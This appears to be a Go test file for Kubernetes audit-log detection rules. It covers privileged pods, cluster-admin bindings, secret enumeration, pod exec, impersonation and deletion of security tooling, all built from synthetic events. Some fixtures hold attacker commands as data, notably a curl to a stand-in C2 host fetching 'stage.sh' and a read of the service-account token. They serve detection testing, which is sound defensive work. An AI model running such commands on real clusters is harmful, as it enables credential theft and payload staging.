package detect

import (
	"fmt"
	"reflect"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
)

func k8sTestBaseTime() time.Time {
	return time.Date(2026, 7, 10, 14, 0, 0, 0, time.UTC)
}

func mkK8sEvent(id string, at time.Time, extra map[string]string) model.Event {
	cp := make(map[string]string, len(extra)+2)
	for k, v := range extra {
		cp[k] = v
	}
	if _, ok := cp["cloud_provider"]; !ok {
		cp["cloud_provider"] = "eks"
	}
	if _, ok := cp["stage"]; !ok {
		cp["stage"] = "ResponseComplete"
	}
	return model.Event{
		ID:            id,
		CaseID:        "case-k8s-syn",
		Host:          "eks-cluster-synthetic-01",
		EventType:     eventK8sAuditEntry,
		Timestamp:     at,
		User:          cp["username"],
		NetworkSource: cp["source_ip"],
		Extra:         cp,
	}
}

func TestK8sPrivilegedOrHostPathPod(t *testing.T) {
	base := k8sTestBaseTime()
	r := k8sPrivilegedOrHostPathPod{}

	events := []model.Event{
		// Positive 1: privileged pod in default namespace.
		mkK8sEvent("k8s-priv-1", base, map[string]string{
			"verb":             "create",
			"resource":         "pods",
			"namespace":        "default",
			"object_name":      "debug-escape-01",
			"username":         "dev-ops@example.com",
			"source_ip":        "198.51.100.12",
			"response_code":    "201",
			"pod_privileged":   "true",
			"pod_host_network": "true",
			"request_uri":      "/api/v1/namespaces/default/pods?token=supersecretvalue999",
		}),
		// Positive 2: hostPID daemonset in app namespace.
		mkK8sEvent("k8s-priv-2", base.Add(2*time.Minute), map[string]string{
			"verb":          "patch",
			"resource":      "daemonsets",
			"namespace":     "payments",
			"object_name":   "node-diag-ds",
			"username":      "ci-runner@example.com",
			"source_ip":     "198.51.100.13",
			"response_code": "200",
			"pod_host_pid":  "true",
		}),
		// Positive 3: sensitive hostPath (/var/run/docker.sock and /etc/shadow).
		mkK8sEvent("k8s-priv-3", base.Add(4*time.Minute), map[string]string{
			"verb":          "create",
			"resource":      "deployments",
			"namespace":     "staging",
			"object_name":   "sock-mount-app",
			"username":      "attacker@example.com",
			"source_ip":     "203.0.113.45",
			"response_code": "",
			"host_paths":    "/var/log/app, /var/run/docker.sock, /etc/kubernetes",
		}),
		// Positive 4: root mount "/" in kube-system by non-system user (NOT allowlisted).
		mkK8sEvent("k8s-priv-4", base.Add(6*time.Minute), map[string]string{
			"verb":          "create",
			"resource":      "pods",
			"namespace":     "kube-system",
			"object_name":   "kube-proxy-backdoor",
			"username":      "external-user@example.com",
			"source_ip":     "203.0.113.46",
			"response_code": "201",
			"host_paths":    "/",
		}),
		// Positive 5: kube-system daemon-set-controller acting OUTSIDE kube-system (NOT allowlisted).
		mkK8sEvent("k8s-priv-5", base.Add(8*time.Minute), map[string]string{
			"verb":           "create",
			"resource":       "pods",
			"namespace":      "default",
			"object_name":    "rogue-pod",
			"username":       "system:serviceaccount:kube-system:daemon-set-controller",
			"source_ip":      "192.0.2.10",
			"response_code":  "201",
			"pod_privileged": "true",
		}),
		// Negative 1: allowlisted daemon-set-controller in kube-system.
		mkK8sEvent("k8s-benign-1", base.Add(1*time.Minute), map[string]string{
			"verb":           "create",
			"resource":       "pods",
			"namespace":      "kube-system",
			"object_name":    "aws-node-abc12",
			"username":       "system:serviceaccount:kube-system:daemon-set-controller",
			"source_ip":      "192.0.2.11",
			"response_code":  "201",
			"pod_privileged": "true",
			"host_paths":     "/var/run/docker.sock,/etc",
		}),
		// Negative 2: allowlisted calico-node SA in kube-system.
		mkK8sEvent("k8s-benign-2", base.Add(3*time.Minute), map[string]string{
			"verb":           "update",
			"resource":       "daemonsets",
			"namespace":      "kube-system",
			"object_name":    "calico-node",
			"username":       "system:serviceaccount:kube-system:calico-node",
			"source_ip":      "192.0.2.12",
			"response_code":  "200",
			"pod_privileged": "true",
			"pod_host_pid":   "true",
		}),
		// Negative 3: benign non-sensitive hostPath (/var/log/pods, /etcetera).
		mkK8sEvent("k8s-benign-3", base.Add(5*time.Minute), map[string]string{
			"verb":          "create",
			"resource":      "pods",
			"namespace":     "default",
			"object_name":   "log-reader",
			"username":      "dev@example.com",
			"source_ip":     "198.51.100.20",
			"response_code": "201",
			"host_paths":    "/var/log/pods, /tmp/cache, /etcetera/data",
		}),
		// Negative 4: denied 403 request.
		mkK8sEvent("k8s-benign-4", base.Add(7*time.Minute), map[string]string{
			"verb":           "create",
			"resource":       "pods",
			"namespace":      "default",
			"object_name":    "blocked-pod",
			"username":       "attacker@example.com",
			"source_ip":      "203.0.113.99",
			"response_code":  "403",
			"pod_privileged": "true",
		}),
	}

	got := r.Evaluate(events)
	if len(got) != 5 {
		t.Fatalf("expected 5 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s on %s", f.Severity, f.Confidence, f.Title)
		}
		if strings.Contains(f.Description, "supersecretvalue999") {
			t.Errorf("secret query token leaked into description: %s", f.Description)
		}
	}
}

func TestK8sClusterAdminBinding(t *testing.T) {
	base := k8sTestBaseTime()
	r := k8sClusterAdminBinding{}

	events := []model.Event{
		// Positive 1: ClusterRoleBinding to cluster-admin.
		mkK8sEvent("crb-1", base, map[string]string{
			"verb":             "create",
			"resource":         "clusterrolebindings",
			"object_name":      "backdoor-admin-crb",
			"cluster_role_ref": "cluster-admin",
			"binding_subjects": "User:rogue@example.com",
			"username":         "compromised-ci@example.com",
			"source_ip":        "198.51.100.55",
			"response_code":    "201",
		}),
		// Positive 2: RoleBinding referencing cluster-admin.
		mkK8sEvent("rb-2", base.Add(time.Minute), map[string]string{
			"verb":             "patch",
			"resource":         "rolebindings",
			"namespace":        "prod",
			"object_name":      "prod-admin-rb",
			"cluster_role_ref": "cluster-admin",
			"binding_subjects": "ServiceAccount:prod:default",
			"username":         "ops@example.com",
			"source_ip":        "198.51.100.56",
			"response_code":    "200",
		}),
		// Negative 1: system:apiserver bootstrap.
		mkK8sEvent("crb-boot", base.Add(2*time.Minute), map[string]string{
			"verb":             "create",
			"resource":         "clusterrolebindings",
			"object_name":      "system:cluster-admin",
			"cluster_role_ref": "cluster-admin",
			"username":         "system:apiserver",
			"source_ip":        "192.0.2.1",
			"response_code":    "201",
		}),
		// Negative 2: non-cluster-admin role (view).
		mkK8sEvent("crb-view", base.Add(3*time.Minute), map[string]string{
			"verb":             "create",
			"resource":         "clusterrolebindings",
			"object_name":      "readonly-crb",
			"cluster_role_ref": "view",
			"username":         "ops@example.com",
			"source_ip":        "198.51.100.56",
			"response_code":    "201",
		}),
		// Negative 3: denied 403.
		mkK8sEvent("crb-denied", base.Add(4*time.Minute), map[string]string{
			"verb":             "create",
			"resource":         "clusterrolebindings",
			"object_name":      "denied-crb",
			"cluster_role_ref": "cluster-admin",
			"username":         "attacker@example.com",
			"source_ip":        "203.0.113.10",
			"response_code":    "403",
		}),
	}

	got := r.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("expected 2 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s", f.Severity, f.Confidence)
		}
	}
}

func TestK8sSecretMassEnumeration(t *testing.T) {
	base := k8sTestBaseTime()
	r := k8sSecretMassEnumeration{}

	var events []model.Event
	// Positive: 10 secret gets in 9 minutes by non-controller user.
	for i := 0; i < 10; i++ {
		events = append(events, mkK8sEvent(fmt.Sprintf("sec-pos-%d", i), base.Add(time.Duration(i)*time.Minute), map[string]string{
			"verb":          "get",
			"resource":      "secrets",
			"namespace":     "prod",
			"object_name":   fmt.Sprintf("db-cred-%02d", i),
			"username":      "stolen-sa@example.com",
			"source_ip":     "203.0.113.70",
			"response_code": "200",
		}))
	}
	// Negative 1: 9 secret gets (below threshold 10).
	for i := 0; i < 9; i++ {
		events = append(events, mkK8sEvent(fmt.Sprintf("sec-low-%d", i), base.Add(time.Duration(i)*30*time.Second), map[string]string{
			"verb":          "get",
			"resource":      "secrets",
			"namespace":     "staging",
			"object_name":   fmt.Sprintf("app-secret-%02d", i),
			"username":      "app-deployer@example.com",
			"source_ip":     "198.51.100.30",
			"response_code": "200",
		}))
	}
	// Negative 2: 15 secret lists by core Kubernetes controllers (excluded).
	controllers := []string{
		"system:kube-controller-manager",
		"system:kube-scheduler",
		"system:apiserver",
		"system:node:worker-01",
		"system:serviceaccount:kube-system:external-secrets",
	}
	for _, ctrl := range controllers {
		for i := 0; i < 12; i++ {
			events = append(events, mkK8sEvent(fmt.Sprintf("sec-ctrl-%s-%d", ctrl, i), base.Add(time.Duration(i)*10*time.Second), map[string]string{
				"verb":          "list",
				"resource":      "secrets",
				"namespace":     "kube-system",
				"username":      ctrl,
				"source_ip":     "192.0.2.5",
				"response_code": "200",
			}))
		}
	}
	// Negative 3: 10 secret gets spread >10 minutes apart (2m spacing -> 18m total, max 6 in any 10m window).
	for i := 0; i < 10; i++ {
		events = append(events, mkK8sEvent(fmt.Sprintf("sec-spread-%d", i), base.Add(time.Duration(i)*2*time.Minute), map[string]string{
			"verb":          "get",
			"resource":      "secrets",
			"namespace":     "dev",
			"object_name":   fmt.Sprintf("spread-sec-%d", i),
			"username":      "slow-reader@example.com",
			"source_ip":     "198.51.100.40",
			"response_code": "200",
		}))
	}
	// Negative 4: 12 failed 403 secret reads.
	for i := 0; i < 12; i++ {
		events = append(events, mkK8sEvent(fmt.Sprintf("sec-403-%d", i), base.Add(time.Duration(i)*10*time.Second), map[string]string{
			"verb":          "get",
			"resource":      "secrets",
			"namespace":     "prod",
			"username":      "denied@example.com",
			"source_ip":     "203.0.113.71",
			"response_code": "403",
		}))
	}

	got := r.Evaluate(events)
	if len(got) != 1 {
		t.Fatalf("expected 1 finding, got %d: %+v", len(got), got)
	}
	f := got[0]
	if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
		t.Errorf("unexpected level %s/%s", f.Severity, f.Confidence)
	}
	if len(f.SupportingEvents) != 10 {
		t.Errorf("expected 10 supporting event IDs in burst, got %d", len(f.SupportingEvents))
	}
}

func TestK8sInteractivePodExec_GroupingAndRedaction(t *testing.T) {
	base := k8sTestBaseTime()
	r := k8sInteractivePodExec{}

	events := []model.Event{
		// Cluster 1: two exec events on same pod within 15m -> 1 grouped finding.
		mkK8sEvent("exec-1", base, map[string]string{
			"verb":          "create",
			"resource":      "pods",
			"subresource":   "exec",
			"namespace":     "prod",
			"object_name":   "api-web-7c9d",
			"username":      "ops-compromised@example.com",
			"source_ip":     "203.0.113.80",
			"response_code": "200",
			"exec_command":  "curl -H 'Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.signatureTokenValue' https://c2.example.com/stage.sh --password MyTopSecretPass123",
		}),
		mkK8sEvent("exec-2", base.Add(5*time.Minute), map[string]string{
			"verb":          "get",
			"resource":      "pods",
			"subresource":   "exec",
			"namespace":     "prod",
			"object_name":   "api-web-7c9d",
			"username":      "ops-compromised@example.com",
			"source_ip":     "203.0.113.80",
			"response_code": "200",
			"exec_command":  "/bin/sh -c id",
		}),
		// Cluster 2: same pod/user >15m later -> separate finding.
		mkK8sEvent("exec-3", base.Add(25*time.Minute), map[string]string{
			"verb":          "create",
			"resource":      "pods",
			"subresource":   "exec",
			"namespace":     "prod",
			"object_name":   "api-web-7c9d",
			"username":      "ops-compromised@example.com",
			"source_ip":     "203.0.113.80",
			"response_code": "200",
			"exec_command":  "cat /var/run/secrets/kubernetes.io/serviceaccount/token",
		}),
		// Cluster 3: portforward subresource.
		mkK8sEvent("pf-1", base.Add(2*time.Minute), map[string]string{
			"verb":          "create",
			"resource":      "pods",
			"subresource":   "portforward",
			"namespace":     "db",
			"object_name":   "postgres-0",
			"username":      "ops-compromised@example.com",
			"source_ip":     "203.0.113.80",
			"response_code": "200",
		}),
		// Negative 1: benign logs subresource.
		mkK8sEvent("logs-1", base.Add(3*time.Minute), map[string]string{
			"verb":          "get",
			"resource":      "pods",
			"subresource":   "log",
			"namespace":     "prod",
			"object_name":   "api-web-7c9d",
			"username":      "dev@example.com",
			"source_ip":     "198.51.100.10",
			"response_code": "200",
		}),
		// Negative 2: denied 403 exec.
		mkK8sEvent("exec-403", base.Add(4*time.Minute), map[string]string{
			"verb":          "create",
			"resource":      "pods",
			"subresource":   "exec",
			"namespace":     "prod",
			"object_name":   "api-web-7c9d",
			"username":      "attacker@example.com",
			"source_ip":     "203.0.113.81",
			"response_code": "403",
			"exec_command":  "whoami",
		}),
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings (2 exec clusters + 1 portforward), got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityHigh || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s", f.Severity, f.Confidence)
		}
		if strings.Contains(f.Description, "MyTopSecretPass123") || strings.Contains(f.Description, "signatureTokenValue") {
			t.Errorf("exec_command secret leaked into description: %s", f.Description)
		}
	}
}

func TestK8sImpersonationOrAnonymousAbuse(t *testing.T) {
	base := k8sTestBaseTime()
	r := k8sImpersonationOrAnonymousAbuse{}

	events := []model.Event{
		// Positive 1: user impersonation by regular caller.
		mkK8sEvent("imp-1", base, map[string]string{
			"verb":              "list",
			"resource":          "secrets",
			"namespace":         "kube-system",
			"username":          "dev-compromised@example.com",
			"impersonated_user": "system:masters",
			"source_ip":         "203.0.113.90",
			"response_code":     "200",
		}),
		// Positive 2: system:anonymous accessing secrets.
		mkK8sEvent("anon-1", base.Add(time.Minute), map[string]string{
			"verb":          "list",
			"resource":      "secrets",
			"namespace":     "default",
			"username":      "system:anonymous",
			"source_ip":     "203.0.113.91",
			"request_uri":   "/api/v1/namespaces/default/secrets",
			"response_code": "200",
		}),
		// Negative 1: system:apiserver impersonating (excluded).
		mkK8sEvent("imp-sys", base.Add(2*time.Minute), map[string]string{
			"verb":              "get",
			"resource":          "pods",
			"username":          "system:apiserver",
			"impersonated_user": "system:serviceaccount:kube-system:metrics",
			"source_ip":         "192.0.2.1",
			"response_code":     "200",
		}),
		// Negative 2: system:anonymous benign /healthz and /readyz probes.
		mkK8sEvent("anon-healthz", base.Add(3*time.Minute), map[string]string{
			"verb":          "get",
			"username":      "system:anonymous",
			"source_ip":     "192.0.2.2",
			"request_uri":   "/healthz",
			"response_code": "200",
		}),
		mkK8sEvent("anon-version", base.Add(4*time.Minute), map[string]string{
			"verb":          "get",
			"resource":      "pods",
			"username":      "system:anonymous",
			"source_ip":     "192.0.2.2",
			"request_uri":   "/version",
			"response_code": "200",
		}),
		// Negative 3: system:anonymous 401/403 denied on secrets.
		mkK8sEvent("anon-403", base.Add(5*time.Minute), map[string]string{
			"verb":          "list",
			"resource":      "secrets",
			"namespace":     "default",
			"username":      "system:anonymous",
			"source_ip":     "203.0.113.92",
			"request_uri":   "/api/v1/namespaces/default/secrets",
			"response_code": "403",
		}),
	}

	got := r.Evaluate(events)
	if len(got) != 2 {
		t.Fatalf("expected 2 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s", f.Severity, f.Confidence)
		}
	}
}

func TestK8sAuditOrSecurityDaemonSetDeleted(t *testing.T) {
	base := k8sTestBaseTime()
	r := k8sAuditOrSecurityDaemonSetDeleted{}

	events := []model.Event{
		// Positive 1: Falco daemonset deleted.
		mkK8sEvent("del-1", base, map[string]string{
			"verb":          "delete",
			"resource":      "daemonsets",
			"namespace":     "security",
			"object_name":   "falco-sensor",
			"username":      "attacker@example.com",
			"source_ip":     "203.0.113.100",
			"response_code": "200",
		}),
		// Positive 2: Kyverno validatingwebhookconfiguration deleted.
		mkK8sEvent("del-2", base.Add(time.Minute), map[string]string{
			"verb":          "delete",
			"resource":      "validatingwebhookconfigurations",
			"object_name":   "kyverno-resource-validating-webhook-cfg",
			"username":      "attacker@example.com",
			"source_ip":     "203.0.113.100",
			"response_code": "200",
		}),
		// Positive 3: deletecollection in wiz namespace.
		mkK8sEvent("del-3", base.Add(2*time.Minute), map[string]string{
			"verb":          "deletecollection",
			"resource":      "deployments",
			"namespace":     "wiz-runtime",
			"object_name":   "collector",
			"username":      "attacker@example.com",
			"source_ip":     "203.0.113.100",
			"response_code": "200",
		}),
		// Negative 1: unrelated app deployment deleted (also checks "wizard" does not false-match "wiz").
		mkK8sEvent("del-app", base.Add(3*time.Minute), map[string]string{
			"verb":          "delete",
			"resource":      "deployments",
			"namespace":     "apps",
			"object_name":   "setup-wizard-frontend",
			"username":      "ci@example.com",
			"source_ip":     "198.51.100.15",
			"response_code": "200",
		}),
		// Negative 2: failed 403 delete on fluent-bit.
		mkK8sEvent("del-403", base.Add(4*time.Minute), map[string]string{
			"verb":          "delete",
			"resource":      "daemonsets",
			"namespace":     "logging",
			"object_name":   "fluent-bit",
			"username":      "attacker@example.com",
			"source_ip":     "203.0.113.101",
			"response_code": "403",
		}),
	}

	got := r.Evaluate(events)
	if len(got) != 3 {
		t.Fatalf("expected 3 findings, got %d: %+v", len(got), got)
	}
	for _, f := range got {
		if f.Severity != model.SeverityCritical || f.Confidence != model.ConfidenceHigh {
			t.Errorf("unexpected level %s/%s", f.Severity, f.Confidence)
		}
	}
}

func TestCloudK8sRules_ZeroTimestampInputsCatalogAndDeterminism(t *testing.T) {
	base := k8sTestBaseTime()

	// Build a combined set exercising all 6 rules + undated events + unrelated noise.
	events := []model.Event{
		{ID: "noise-1", CaseID: "case-k8s-syn", EventType: model.EventProcessCreate, Timestamp: base, Host: "node-01", ProcessName: "bash"},
		mkK8sEvent("u-priv", time.Time{}, map[string]string{
			"verb": "create", "resource": "pods", "namespace": "default", "object_name": "undated-priv",
			"username": "u@example.com", "response_code": "201", "pod_privileged": "true",
		}),
		mkK8sEvent("u-crb", time.Time{}, map[string]string{
			"verb": "create", "resource": "clusterrolebindings", "object_name": "undated-crb",
			"cluster_role_ref": "cluster-admin", "username": "u@example.com", "response_code": "201",
		}),
		mkK8sEvent("u-exec", time.Time{}, map[string]string{
			"verb": "create", "resource": "pods", "subresource": "exec", "namespace": "default",
			"object_name": "undated-pod", "username": "u@example.com", "response_code": "200", "exec_command": "id",
		}),
		mkK8sEvent("u-imp", time.Time{}, map[string]string{
			"verb": "get", "resource": "secrets", "username": "u@example.com",
			"impersonated_user": "system:masters", "response_code": "200",
		}),
		mkK8sEvent("u-del", time.Time{}, map[string]string{
			"verb": "delete", "resource": "daemonsets", "namespace": "security",
			"object_name": "falco", "username": "u@example.com", "response_code": "200",
		}),
	}
	for i := 0; i < 10; i++ {
		events = append(events, mkK8sEvent(fmt.Sprintf("d-sec-%d", i), base.Add(time.Duration(i)*30*time.Second), map[string]string{
			"verb": "get", "resource": "secrets", "namespace": "prod",
			"object_name": fmt.Sprintf("s-%d", i), "username": "harvester@example.com",
			"source_ip": "203.0.113.5", "response_code": "200",
		}))
	}

	// Reversed copy for determinism check.
	reversed := make([]model.Event, len(events))
	for i := range events {
		reversed[len(events)-1-i] = events[i]
	}

	rank := map[string]int{
		model.SeverityLow: 1, model.SeverityMedium: 2, model.SeverityHigh: 3, model.SeverityCritical: 4,
	}
	confRank := map[string]int{
		model.ConfidenceLow: 1, model.ConfidenceMedium: 2, model.ConfidenceHigh: 3,
	}

	stripCreatedAt := func(in []model.Finding) []model.Finding {
		cp := make([]model.Finding, len(in))
		copy(cp, in)
		for i := range cp {
			cp[i].CreatedAt = time.Time{}
		}
		return cp
	}

	type inputDeclarer interface {
		Inputs() model.EventFilter
	}

	for _, r := range cloudK8sRules() {
		full := r.Evaluate(events)
		if len(full) == 0 {
			t.Fatalf("rule %s produced 0 findings on combined test set", r.ID())
		}
		decl, ok := r.(inputDeclarer)
		if !ok {
			t.Fatalf("rule %s does not implement Inputs()", r.ID())
		}
		filtered, err := model.SliceSource(events).Load(decl.Inputs())
		if err != nil {
			t.Fatalf("Load(%s.Inputs()): %v", r.ID(), err)
		}
		narrow := r.Evaluate(filtered)
		if !reflect.DeepEqual(stripCreatedAt(full), stripCreatedAt(narrow)) {
			t.Errorf("rule %s Inputs() mismatch: full=%d narrow=%d", r.ID(), len(full), len(narrow))
		}
		revGot := r.Evaluate(reversed)
		if !reflect.DeepEqual(stripCreatedAt(full), stripCreatedAt(revGot)) {
			t.Errorf("rule %s not deterministic on reversed input", r.ID())
		}

		doc, ok := DocFor(r.ID())
		if !ok {
			t.Fatalf("rule %s missing from catalog", r.ID())
		}
		for _, f := range full {
			if strings.Contains(f.Title+" "+f.Description, "0001") {
				t.Errorf("rule %s emitted year 0001 on undated input: %s | %s", r.ID(), f.Title, f.Description)
			}
			if !f.FirstSeen.IsZero() && f.FirstSeen.Year() < 1900 {
				t.Errorf("rule %s FirstSeen year=%d", r.ID(), f.FirstSeen.Year())
			}
			if rank[f.Severity] < rank[doc.BaseSeverity] || rank[f.Severity] > rank[doc.MaxSeverity] {
				t.Errorf("rule %s severity %q outside catalog band %q..%q", r.ID(), f.Severity, doc.BaseSeverity, doc.MaxSeverity)
			}
			if confRank[f.Confidence] < confRank[doc.BaseConfidence] || confRank[f.Confidence] > confRank[doc.MaxConfidence] {
				t.Errorf("rule %s confidence %q outside catalog band %q..%q", r.ID(), f.Confidence, doc.BaseConfidence, doc.MaxConfidence)
			}
		}
	}
}
